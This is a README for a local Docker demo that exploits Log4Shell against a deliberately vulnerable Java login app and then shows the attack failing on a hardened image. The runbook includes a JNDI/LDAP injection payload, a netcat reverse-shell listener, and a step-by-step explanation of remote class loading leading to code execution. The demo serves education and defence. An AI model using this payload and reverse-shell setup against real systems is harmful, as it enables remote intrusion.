# Chainguard Log4Shell Demo — before & after

A self-contained, local demo that shows **Chainguard's value in one sitting**:
take an ordinary Java login app, run it on an old base image with a vulnerable
Log4j, pop a **remote shell** via Log4Shell (CVE-2021-44228), then rebuild the
**exact same app** on a Chainguard image and watch the attack — and ~400 CVEs —
disappear.

> **What this proves to a customer:** the application code is correct and
> unchanged. The risk lived in the **base image** and a **dependency**. That is
> precisely what Chainguard images remove.

Everything runs in Docker on a laptop. No cloud, no Internet needed at demo time
(only when first building the images).

---

## TL;DR (the 90-second version)

```bash
docker compose up -d --build        # 1. start vulnerable app, hardened app, attacker
./scripts/exploit.sh                # 2. attack the VULNERABLE app  -> RCE
docker compose exec vulnerable-app cat /tmp/pwned   # 3. proof: code ran on the server
./scripts/scan.sh                   # 4. scan both images -> ~408 CVEs (103 crit+high) vs ~8 (0 crit+high)
./scripts/exploit.sh http://localhost:8081          # 5. same attack on HARDENED app -> nothing
docker compose down                 # 6. clean up
```

---

## What's in the box

| Component | What it is |
|-----------|------------|
| `vulnerable/` | **Before** image: `openjdk:8u181` (EOL) + **Log4j 2.14.1**. Exploitable. |
| `hardened/`   | **After** image: `cgr.dev/chainguard/jre` + **Log4j 2.17.1**. Safe. |
| `app/`        | The single Java login app. **Identical** source for both images. |
| `attacker/`   | Helper container: LDAP referral server + HTTP payload server + shell catcher. |
| `scripts/`    | `exploit.sh` (fire the attack), `scan.sh` (CVE comparison). |
| `COMMANDS.md` | Every command for the full demo, step by step (mirrors the runbook). |
| `scans/`      | `SAMPLE-comparison.md` — captured numbers; run `scan.sh` for live ones. |

Ports when running: vulnerable app `http://localhost:8080`, hardened app
`http://localhost:8081`.

---

## Prerequisites

- **Docker** with Compose v2 (`docker compose`, not `docker-compose`). Docker Desktop is fine.
- A CVE scanner — **grype** (recommended) or **trivy**. Install grype:
  ```bash
  curl -sSfL https://raw.githubusercontent.com/anchore/grype/main/install.sh | sh -s -- -b /usr/local/bin
  ```
- First build pulls base images and compiles marshalsec, so allow a few minutes
  and an Internet connection **once**. After that it runs offline.

---

## The live runbook (what to do in front of a customer)

Open **two terminals** in this folder. Terminal **A** will hold a shell on the
victim; Terminal **B** is where you type commands.

### 0. Build & start everything — *Terminal B*
```bash
docker compose up -d --build
```
Wait until `docker compose ps` shows all three services up. Browse to
<http://localhost:8080> and show the plain **login page**. "Normal app, nothing
special — it just logs each login attempt, like every app does."

### 1. Open a shell catcher on the attacker — *Terminal A*
```bash
docker compose exec attacker nc -lvnp 4444
```
This blocks, waiting. "This is the attacker's listener. Right now, nothing."

### 2. Fire the exploit at the vulnerable app — *Terminal B*
```bash
./scripts/exploit.sh
```
This submits `${jndi:ldap://attacker:1389/Exploit}` as the **username** (and the
User-Agent). The app logs it; Log4j 2.14.1 resolves the lookup, fetches the
attacker's Java class, and runs it.

### 3. You now have a shell — *Terminal A*
The listener springs to life with a `#`/`$` prompt **inside the victim
container**. Type:
```sh
id
hostname
cat /etc/os-release
```
"That's remote code execution from a single login form field. I'm now running
commands on your server." (Type `exit` to drop the shell.)

> **Backup proof** (always works, even if the shell didn't catch): in Terminal B
> ```bash
> docker compose exec vulnerable-app cat /tmp/pwned
> # PWNED via Log4Shell (CVE-2021-44228) on <host> as uid=0(root) ...
> ```

### 4. Show *why* — scan the image — *Terminal B*
```bash
./scripts/scan.sh
```
The SUMMARY at the bottom prints the headline: **~408 total / 103 critical+high**
for the vulnerable image. Point at **CVE-2021-44228 (Critical)** in the log4j-core
rows — the script passes `--by-cve` so the real Log4Shell CVE shows in plaintext
rather than its GHSA alias. "This is what you ship when you build on whatever base
image was handy."

### 5. The fix: rebuild on Chainguard
The hardened image is already built from the **same `app/` source** — only
`hardened/Dockerfile` differs (Chainguard base + Log4j 2.17.1). Show the scan
result for the hardened image (it is in the step 4 output, or re-run it):
```bash
grype login-demo:hardened --by-cve
```
**0 critical, 0 high** (down from 103), total drops from ~408 to ~8 — same
application. Any residual low/medium are OS-library noise, not an exploitable path.

### 6. Same attack, hardened app — *Terminal B*
```bash
./scripts/exploit.sh http://localhost:8081
```
Check Terminal A: **no shell**. Check the backup proof:
```bash
docker compose exec hardened-app ls /tmp/pwned    # No such file
```
"Identical attack. Nothing happens. The JNDI lookup feature that made this
possible doesn't exist in patched Log4j, and the image has no CVEs to stand on."

### 7. Clean up
```bash
docker compose down
```

---

## The slide in one table

| | Before | After (Chainguard) |
|---|---|---|
| Base image | `openjdk:8u181` (years EOL) | `cgr.dev/chainguard/jre` |
| Log4j | 2.14.1 | 2.17.1 |
| **Critical + High CVEs** | **~103** | **0** |
| Total known CVEs | **~408** | **~8** (low/medium OS noise) |
| Log4Shell | **RCE / shell** | **Attack fails** |
| App code | *unchanged* | *unchanged* |

> Numbers from a real grype run; they drift with DB updates. The headline is the
> **critical/high count going to zero** and Log4Shell no longer firing.

**Message:** you didn't fix your code — there was nothing wrong with it. You
changed where you build. Chainguard gives you minimal, nonroot, CVE-free base
images and current, patched components, so the same app ships without the
baggage that attackers live on.

---

## How the exploit works (for the technical buyer)

1. The login form logs the username with Log4j 2.14.1.
2. Log4j evaluates `${...}` **lookups inside the message** (on by default in that version).
3. `${jndi:ldap://attacker:1389/Exploit}` makes the JVM do a JNDI/LDAP lookup.
4. The attacker's LDAP server (marshalsec) returns a **reference** to a remote class.
5. The old JVM (pre-8u191) trusts the remote codebase, downloads `Exploit.class`
   over HTTP, and instantiates it → **arbitrary code runs** → reverse shell.

The hardened app breaks this at steps 2–5: patched Log4j removed message
lookups, and the Chainguard image carries no vulnerable base-layer packages.

---

## Troubleshooting

- **`docker compose` not found** → you have the old standalone binary; use
  `docker-compose` or upgrade Docker Desktop.
- **No shell in Terminal A** → make sure you started the listener (step 1)
  *before* firing the exploit, and that you attacked `:8080`. The `/tmp/pwned`
  proof works regardless.
- **Scan says grype/trivy missing** → install grype (see Prerequisites).
- **Chainguard image won't pull** → `cgr.dev/chainguard/jre:latest` is public; if
  your network blocks it, any patched JRE base image makes the same point.
- **Reset between runs** → `docker compose down && docker compose up -d --build`.

---

## Safety & scope

This repository contains an **intentionally vulnerable** application and a
working exploit, built **only** for authorized security education and sales
demonstrations on a local, isolated Docker network. Do not deploy the vulnerable
image anywhere reachable from untrusted networks. The attack only ever targets
the demo's own containers.
